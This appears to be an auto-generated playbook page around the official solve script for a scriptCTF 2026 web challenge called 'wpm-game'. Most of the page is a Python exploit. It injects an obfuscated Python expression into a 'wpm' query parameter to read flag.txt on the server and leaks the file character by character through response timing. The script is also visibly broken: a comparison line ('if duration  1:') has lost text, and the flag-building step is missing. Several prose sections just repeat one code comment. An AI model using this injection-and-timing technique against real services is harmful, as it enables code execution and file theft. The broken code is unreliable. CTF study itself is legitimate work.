# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FE2D4278C372B665`
> Repository: scriptCTF/scriptCTF2026-OfficialWriteups
> Original path: Web/wpm-game/solve/solve.py
> Source: https://github.com/scriptCTF/scriptCTF2026-OfficialWriteups/blob/1116819e74a78912a74a73a4dbbcfcf89be4ce05/Web/wpm-game/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

# generate file name in bytes([1+1+1])+bytes([1+1]) format # generate helper file (app.py) in bytes([1+1+1])+bytes([1+1]) format

## Concept

# generate file name in bytes([1+1+1])+bytes([1+1]) format # generate helper file (app.py) in bytes([1+1+1])+bytes([1+1]) format

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- web_exploitation

## Tools

file

## Phases

### analysis: Review the documented script

# generate file name in bytes([1+1+1])+bytes([1+1]) format # generate helper file (app.py) in bytes([1+1+1])+bytes([1+1]) format

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
import requests
import time

def gen(flag_file, helper_file, index, guess):
    payload = ""
    payload += "1111**((1111)*("
    # generate file name in bytes([1+1+1])+bytes([1+1]) format
    file_gen = ""
    for char in flag_file:
        file_gen += "bytes(["
        for _ in range(ord(char)):
            file_gen += "1+"
        file_gen = file_gen[:-1]
        file_gen += "])+"

    file_gen = file_gen[:-1]
    # generate helper file (app.py) in bytes([1+1+1])+bytes([1+1]) format
    helper_file_gen = ""
    for char in helper_file:
        helper_file_gen += "bytes(["
        for _ in range(ord(char)):
            helper_file_gen += "1+"
        helper_file_gen = helper_file_gen[:-1]
        helper_file_gen += "])+"

    helper_file_gen = helper_file_gen[:-1]
    
    guess_gen = "bytes(["
    for _ in range(ord(guess)):
        guess_gen += "1+"
    guess_gen = guess_gen[:-1]
    guess_gen += "])"

    # generate index for flag character
    idx = ""
    if index == 0:
        idx = "1-1"
    else:
        for _ in range(index):
            idx += "1+"
        idx = idx[:-1]
    # generate index to compare with in helper file
    helper_file_data = [*open("../src/app.py")]
    for i, j in enumerate(helper_file_data):
        if guess in j:
            helper_index_1 = i
            helper_index_2 = j.index(guess)
            break

    helper_idx_1 = ""
    if helper_index_1 == 0:
        helper_idx_1 = "1-1"
    else:
        for _ in range(helper_index_1):
            helper_idx_1 += "1+"
        helper_idx_1 = helper_idx_1[:-1]

    helper_idx_2 = ""
    if helper_index_2 == 0:
        helper_idx_2 = "1-1"
    else:
        for _ in range(helper_index_2):
            helper_idx_2 += "1+"
        helper_idx_2 = helper_idx_2[:-1]

    payload += f"id(([*open({file_gen})])[1-1][{idx}])-id(([*open({helper_file_gen})])[{helper_idx_1}][{helper_idx_2}])))"

    return payload
flag = ""
URL = "http://127.0.0.1:5000/rate"
ALPHA = "01234567890CTF_abcdefghijklmnopqrstuvwxyz{}"
for i in range(100):
    # store = []
    not_num = False
    for guess in ALPHA:
    # for guess in "rstuv":
        if not_num:
            if guess in "0123456789": # skip over numbers and save time
                continue
        print(guess, end='\r')
        payload = gen("flag.txt", "app.py", i, guess)
        params = {"wpm": payload}
        r = requests.get(URL, params=params)
        time.sleep(0.2)
        duration = r.elapsed.total_seconds()
        if duration  1:
            not_num = True # No numbers needed
    if flag[-1] == "}":
        break
    #     store.append(duration)
    # # print(store)
    # for t in store:
    #     if t < 0.007:
    #         flag += ALPHA[store.index(t)]
    #         print(flag)
    #         break
    # break
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `scriptCTF/scriptCTF2026-OfficialWriteups`
- Path: `Web/wpm-game/solve/solve.py`
- Commit: `1116819e74a78912a74a73a4dbbcfcf89be4ce05`
- URL: https://github.com/scriptCTF/scriptCTF2026-OfficialWriteups/blob/1116819e74a78912a74a73a4dbbcfcf89be4ce05/Web/wpm-game/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
